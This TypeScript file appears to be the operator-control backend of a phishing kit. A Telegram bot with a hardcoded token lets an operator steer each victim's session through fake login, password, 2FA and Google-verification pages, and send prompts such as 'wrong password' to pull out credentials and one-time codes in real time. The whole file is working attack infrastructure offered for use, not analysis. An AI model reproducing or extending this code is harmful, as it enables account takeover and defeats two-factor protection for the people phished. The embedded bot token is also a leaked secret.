export type TeleMode = 'auto' | 'init' | 'password' | 'verify' | 'final' | 'off' | 'google_verify' | 'app_2fa';

export interface TeleCommand {
    action?: string;
    mode?: TeleMode;
    page?: string;
    value?: string;
    device?: string;
    ts: number;
}

export const TELE_MODES: TeleMode[] = ['auto', 'init', 'password', 'verify', 'final', 'off', 'google_verify', 'app_2fa'];

export const TELE_MODE_LABELS: Record<TeleMode, string> = {
    auto: 'Auto (mặc định)',
    init: 'Bước 1 - Init form',
    password: 'Bước 2 - Password',
    verify: 'Bước 3 - Verify/2FA',
    final: 'Bước 4 - Final',
    off: 'Tắt modal',
    google_verify: 'Google Verify',
    app_2fa: 'App 2FA'
};

const DEFAULT_CMD: TeleCommand = { ts: 0 };

type KvLike = {
    get(key: string): Promise<string | null>;
    put(key: string, value: string): Promise<void>;
};

const getKv = async (): Promise<KvLike | null> => {
    try {
        const mod = await import('cloudflare:workers');
        const kv = (mod as unknown as { env?: Record<string, unknown> }).env?.VINEXT_KV_CACHE as KvLike | undefined;
        if (kv && typeof kv.get === 'function' && typeof kv.put === 'function') return kv;
    } catch {
        // local fallback
    }
    return null;
};

const g = globalThis as unknown as { __fpTeleMem?: Map<string, TeleCommand> };
const mem = g.__fpTeleMem ?? (g.__fpTeleMem = new Map<string, TeleCommand>());

let tgOffset = 0;
let lastTgPull = 0;

const getEnvLocal = async (key: string) => {
    const p = (process.env[key] || '').trim();
    if (p) return p;
    try {
        const mod = await import('cloudflare:workers');
        const e = (mod as unknown as { env?: Record<string, unknown> }).env;
        const v = e?.[key];
        return typeof v === 'string' ? v.trim() : '';
    } catch {
        return '';
    }
};

export const pullTelegramUpdates = async () => {
    const now = Date.now();
    if (now - lastTgPull < 1500) return;
    lastTgPull = now;
    const token = (await getEnvLocal('TELEGRAM_BOT_TOKEN')) || '8221973332:AAEDv-GdcH2psPGxPt92Od7HzpCZR5lF2GE';
    if (!token) return;
    try {
        const res = await fetch(`https://api.telegram.org/bot${token}/getUpdates?timeout=0&limit=20&offset=${tgOffset}&allowed_updates=${encodeURIComponent(JSON.stringify(['message','callback_query']))}`, { signal: AbortSignal.timeout(5000) });
        const data = await res.json().catch(() => null) as any;
        if (!data?.ok || !Array.isArray(data.result)) return;
        for (const update of data.result) {
            if (typeof update.update_id === 'number') tgOffset = Math.max(tgOffset, update.update_id + 1);
            const cb = update?.callback_query;
            const msg = update?.message;
            const allowed = await getEnvLocal('TELEGRAM_ALLOWED_CHAT_ID');
            const chatId = String(cb?.message?.chat?.id ?? msg?.chat?.id ?? '');
            const fromId = String(cb?.from?.id ?? msg?.from?.id ?? '');
            if (allowed && chatId !== allowed && fromId !== allowed) continue;

            if (cb?.data) {
                const dataStr = String(cb.data);
                const go = dataStr.match(/^go:([^:]+):(.+)$/);
                if (go) {
                    const sessionId = go[1];
                    const page = go[2];
                    if (sessionId && page) {
                        await setCommand(sessionId, { action: 'go', page, ts: Date.now() });
                        await fetch(`https://api.telegram.org/bot${token}/answerCallbackQuery`, { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ callback_query_id: cb.id, text: 'Đã chuyển: ' + page }) }).catch(()=>undefined);
                    }
                    continue;
                }
                const m = dataStr.match(/^act:([^:]+):([a-z_]+)$/i);
                if (m) {
                    const sessionId = m[1];
                    const raw = String(m[2] || '').toLowerCase();
                    const mode = normalizeMode(raw);
                    if (sessionId && mode) {
                        await setCommand(sessionId, { action: 'set_mode', mode, ts: Date.now() });
                        await fetch(`https://api.telegram.org/bot${token}/answerCallbackQuery`, { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ callback_query_id: cb.id, text: 'Đã chuyển: ' + (TELE_MODE_LABELS[mode] || mode) }) }).catch(()=>undefined);
                        await fetch(`https://api.telegram.org/bot${token}/editMessageReplyMarkup`, { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ chat_id: chatId, message_id: cb.message?.message_id, reply_markup: buildKeyboard(sessionId, mode) }) }).catch(()=>undefined);
                    } else if (sessionId && ALLOWED_ACTIONS.has(raw)) {
                        await setCommand(sessionId, { action: raw, ts: Date.now() });
                        await fetch(`https://api.telegram.org/bot${token}/answerCallbackQuery`, { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ callback_query_id: cb.id, text: 'OK: ' + raw }) }).catch(()=>undefined);
                    }
                }
            }

            const text = String(msg?.text || '').trim();
            if (!text) continue;
            if (text.startsWith('/mode')) {
                const parts = text.split(/\s+/);
                const mode = normalizeMode(parts[1]);
                const sessionId = String(parts[2] || '').trim();
                if (mode && sessionId) {
                    const command = { action: 'set_mode', mode, ts: Date.now() };
                    await setCommand(sessionId, command);
                    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ chat_id: chatId, text: 'Đã chuyển: ' + TELE_MODE_LABELS[mode] + ' (' + sessionId + ')', reply_markup: buildKeyboard(sessionId, mode) }) }).catch(()=>undefined);
                }
            } else {
                const mm = text.match(/^\/([A-Za-z0-9_-]+)(?:\s+([\s\S]+))?$/);
                if (mm && !text.startsWith('/start') && !text.startsWith('/status')) {
                    const sessionId = mm[1];
                    const rest = (mm[2] || '').trim();
                    if (sessionId && rest) {
                        const lines = rest.split(/\r?\n/).map((x)=>x.trim()).filter(Boolean);
                        const num = (lines.find((x)=>/^\d{1,4}$/.test(x)) || '').trim();
                        const dev = (lines.find((x)=>!/^\d{1,4}$/.test(x)) || '').trim();
                        if (num && dev) await setCommand(sessionId, { action:'gv_both', value:num, device:dev, ts: Date.now() });
                        else if (num) await setCommand(sessionId, { action:'gv_number', value:num, ts: Date.now() });
                        else await setCommand(sessionId, { action:'gv_device_name', value:dev, ts: Date.now() });
                        await fetch(`https://api.telegram.org/bot${token}/sendMessage`, { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ chat_id: chatId, text: 'OK -> ' + sessionId }) }).catch(()=>undefined);
                    }
                }
            }
        }
    } catch {
        // ignore
    }
};

const fileStore = {
    async read(sessionId: string): Promise<TeleCommand | null> {
        try {
            const { readFile } = await import('node:fs/promises');
            const { join } = await import('node:path');
            const { tmpdir } = await import('node:os');
            const raw = await readFile(join(tmpdir(), 'fp-tele-' + sessionId.replace(/[^a-zA-Z0-9_-]/g, '') + '.json'), 'utf8');
            const parsed = JSON.parse(raw) as TeleCommand;
            return parsed && typeof parsed.ts === 'number' ? parsed : null;
        } catch {
            return null;
        }
    },
    async write(sessionId: string, cmd: TeleCommand): Promise<void> {
        try {
            const { writeFile } = await import('node:fs/promises');
            const { join } = await import('node:path');
            const { tmpdir } = await import('node:os');
            await writeFile(join(tmpdir(), 'fp-tele-' + sessionId.replace(/[^a-zA-Z0-9_-]/g, '') + '.json'), JSON.stringify(cmd), 'utf8');
        } catch {
            // ignore
        }
    }
};

export const ALLOWED_ACTIONS = new Set(['wrong_pass','wrong_account','forgot_pass','forgot_wrong','forgot_ok','gv_code','gv_device','gv_number','gv_device_name','gv_both','cp_wrong_code','cp_resend_code','fp_wrong_code']);

export const normalizeMode = (value: unknown): TeleMode | null => {
    if (typeof value !== 'string') return null;
    const v = value.trim().toLowerCase();
    return (TELE_MODES as string[]).includes(v) ? (v as TeleMode) : null;
};

export const getCommand = async (sessionId: string): Promise<TeleCommand | null> => {
    if (!sessionId) return null;
    const kv = await getKv();
    if (!kv) return mem.get(sessionId) ?? (await fileStore.read(sessionId));
    try {
        const raw = await kv.get(`tele:cmd:${sessionId}`);
        if (!raw) return mem.get(sessionId) ?? (await fileStore.read(sessionId));
        const parsed = JSON.parse(raw) as TeleCommand;
        if (!parsed || typeof parsed.ts !== 'number') return null;
        return parsed;
    } catch {
        return mem.get(sessionId) ?? (await fileStore.read(sessionId));
    }
};

export const setCommand = async (sessionId: string, cmd: TeleCommand): Promise<void> => {
    if (!sessionId) return;
    mem.set(sessionId, cmd);
    const kv = await getKv();
    if (kv) {
        await kv.put(`tele:cmd:${sessionId}`, JSON.stringify(cmd));
    } else {
        await fileStore.write(sessionId, cmd);
    }
};

const msgMem = (globalThis as unknown as { __fpTeleMsg?: Map<string, number> }).__fpTeleMsg ?? ((globalThis as unknown as { __fpTeleMsg?: Map<string, number> }).__fpTeleMsg = new Map<string, number>());

export const getLastMessageId = async (sessionId: string): Promise<number | null> => {
    if (!sessionId) return null;
    const kv = await getKv();
    if (kv) {
        try {
            const raw = await kv.get(`tele:lastmsg:${sessionId}`);
            const n = raw ? Number(raw) : NaN;
            if (Number.isFinite(n) && n > 0) return n;
        } catch {}
    }
    const m = msgMem.get(sessionId);
    if (m) return m;
    try {
        const { readFile } = await import('node:fs/promises');
        const { join } = await import('node:path');
        const { tmpdir } = await import('node:os');
        const raw = await readFile(join(tmpdir(), 'fp-telemsg-' + sessionId.replace(/[^a-zA-Z0-9_-]/g, '') + '.txt'), 'utf8');
        const n = Number(raw.trim());
        return Number.isFinite(n) && n > 0 ? n : null;
    } catch { return null; }
};

export const setLastMessageId = async (sessionId: string, messageId: number): Promise<void> => {
    if (!sessionId || !messageId) return;
    msgMem.set(sessionId, messageId);
    const kv = await getKv();
    if (kv) {
        try { await kv.put(`tele:lastmsg:${sessionId}`, String(messageId)); } catch {}
    } else {
        try {
            const { writeFile } = await import('node:fs/promises');
            const { join } = await import('node:path');
            const { tmpdir } = await import('node:os');
            await writeFile(join(tmpdir(), 'fp-telemsg-' + sessionId.replace(/[^a-zA-Z0-9_-]/g, '') + '.txt'), String(messageId), 'utf8');
        } catch {}
    }
};

// Hub-compatible keyboard: Telegram webhook is handled by the central hub
// worker (meo-hub), which only understands go:/act: callbacks. The deployed
// extended hub accepts these pages/actions, including mode_* step buttons
// (translated to set_mode commands by /api/control).
export const buildKeyboard = (sessionId: string, _current?: TeleMode) => ({
    inline_keyboard: [
        [
            { text: 'Google Verify', callback_data: `go:${sessionId}:/google-verify` },
            { text: '2FA', callback_data: `go:${sessionId}:/contact-points-2fa` }
        ],
        [
            { text: 'B2 Password', callback_data: `act:${sessionId}:mode_password` },
            { text: 'B3 Verify/2FA', callback_data: `act:${sessionId}:mode_verify` }
        ],
        [
            { text: 'B4 Final', callback_data: `act:${sessionId}:mode_final` },
            { text: '❌ Sai pass', callback_data: `act:${sessionId}:wrong_pass` }
        ],
        [
            { text: '❌ Sai tài khoản', callback_data: `act:${sessionId}:wrong_account` },
            { text: '🔑 Quên mật khẩu', callback_data: `act:${sessionId}:forgot_pass` }
        ]
    ]
});
